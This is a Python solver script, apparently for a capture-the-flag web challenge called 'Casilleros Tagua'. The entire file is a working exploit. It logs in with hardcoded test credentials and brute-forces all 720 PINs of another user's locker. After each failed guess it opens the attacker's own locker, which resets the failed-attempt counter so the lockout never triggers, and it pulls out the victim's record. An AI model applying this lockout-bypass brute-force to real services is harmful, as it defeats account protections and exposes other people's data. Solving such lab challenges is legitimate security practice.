#!/usr/bin/env python3
"""Solver cid98 «Casilleros Tagua» v2 — una sola conexion persistente (http.client), CSRF cacheado,
reset del contador abriendo el casillero propio (14/507) tras cada fallo. Salida con flush inmediato.

Vuln: el contador de intentos fallidos (3 -> bloqueo 2 min, por cuenta) se reinicia al abrir con exito
el casillero propio. Intercalando una apertura del 14 tras cada fallo del 27, el bloqueo nunca salta.
PIN del 27 = 3 cifras distintas (720 candidatos). Ritmo <=20 req/s, en fila, misma conexion.
"""
import re, sys, time, itertools, http.client

HOST = (sys.argv[1] if len(sys.argv) > 1 else "fed757272703.vpd.do").replace("https://", "").strip("/")
CORREO, CLAVE = "rocio@tagua.test", "la-maleta-verde-va-atras"

conn = http.client.HTTPSConnection(HOST, timeout=20)
cookie = ""

def req(method, path, body=None):
    global cookie
    headers = {"User-Agent": "Mozilla/5.0"}
    if cookie:
        headers["Cookie"] = cookie
    if body is not None:
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    conn.request(method, path, body, headers)
    r = conn.getresponse()
    data = r.read().decode("utf-8", "replace")
    sc = r.getheader("Set-Cookie")
    if sc:
        cookie = sc.split(";")[0]
    return r.status, data

import urllib.parse as P
def enc(d): return P.urlencode(d)
def csrf(html):
    m = re.search(r'name="_csrf" value="([^"]+)"', html); return m.group(1) if m else None

def login():
    _, h = req("GET", "/ingresar")
    t = csrf(h)
    req("POST", "/ingresar", enc({"_csrf": t, "correo": CORREO, "clave": CLAVE}))

def tok(path):
    _, h = req("GET", path); return csrf(h)

def locked(h): return bool(re.search(r'bloque', h, re.I))

def esperar_desbloqueo():
    for i in range(14):
        _, h = req("GET", "/casilleros/27")
        if not locked(h):
            print(f"desbloqueado (espera {i})", flush=True); return
        print(f"bloqueado, espero... ({i})", flush=True); time.sleep(12)

def reset14(t14):
    req("POST", "/casilleros/14/abrir", enc({"_csrf": t14, "pin": "507"}))

def main():
    login()
    t27 = tok("/casilleros/27")
    t14 = tok("/casilleros/14")
    esperar_desbloqueo()
    cands = ["".join(p) for p in itertools.permutations("0123456789", 3)]
    print(f"candidatos: {len(cands)}", flush=True)
    t0 = time.time()
    for i, pin in enumerate(cands):
        st, h = req("POST", "/casilleros/27/abrir", enc({"_csrf": t27, "pin": pin}))
        if st == 200 and re.search(r'Guarda ([0-9A-Za-z\-]+)', h):
            g = re.search(r'Guarda ([0-9A-Za-z\-]+)', h).group(1)
            print(f"\n*** PIN={pin} i={i+1} t={time.time()-t0:.1f}s  GUARDA/MARCA={g} ***", flush=True)
            open("/tmp/cid98_ficha_27.html", "w").write(h)
            m = re.search(r'<main.*?</main>', h, re.S)
            print("FICHA:", re.sub(r'\s+', ' ', re.sub(r'<[^>]+>', ' ', m.group(0) if m else h)).strip()[:900], flush=True)
            return 0
        if locked(h):
            print(f"[{i}] pin={pin} LOCK inesperado -> esperar+reset", flush=True)
            esperar_desbloqueo(); login(); t27 = tok("/casilleros/27"); t14 = tok("/casilleros/14")
        else:
            # fallo normal: reset abriendo el 14
            reset14(t14)
        if i % 50 == 0:
            print(f"[{i}] pin={pin} t={time.time()-t0:.0f}s", flush=True)
        time.sleep(0.03)
    print("NO ENCONTRADO", flush=True)
    return 1

if __name__ == "__main__":
    sys.exit(main())
